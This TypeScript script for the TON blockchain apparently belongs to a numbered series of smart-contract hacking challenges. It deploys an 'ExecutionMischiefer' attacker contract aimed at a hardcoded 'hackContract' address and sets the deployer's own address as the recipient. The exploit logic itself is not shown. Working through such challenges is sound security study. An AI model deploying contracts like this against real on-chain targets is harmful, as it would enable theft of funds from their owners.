import { compile, NetworkProvider } from '@ton/blueprint';
import { Address, beginCell, toNano } from '@ton/core';
import { SeedMischieferContract, SeedMischieferInitData } from '../wrappers/16SeedMischiefer';
import { ExecutionMischieferContract, ExecutionMischieferInitData } from '../wrappers/20ExecutionMischiefer';

export async function run(provider: NetworkProvider) {
    const sender = provider.sender();
    if (!sender.address) {
        throw new Error('Sender address is required');
    }

    const hackContract = Address.parse('EQCgXeMTCgOWTO47VfjWlqQQKeAJk8uHQNXW0kZfy3kkuAg4');
    const sendContract = sender.address
    const initData = new ExecutionMischieferInitData(hackContract, sendContract);
    const initCode = await compile('20ExecutionMischiefer');
    const mischiefManagerContract = ExecutionMischieferContract.fromInit(initData, initCode);
    const mischiefManager = provider.open(mischiefManagerContract);

    await mischiefManager.send(sender, toNano('0.01'), beginCell().endCell());
    await provider.waitForDeploy(mischiefManager.address);

    console.log('hack address', await mischiefManager.getHackContract());
    console.log('send address', await mischiefManager.getSendContract());
}
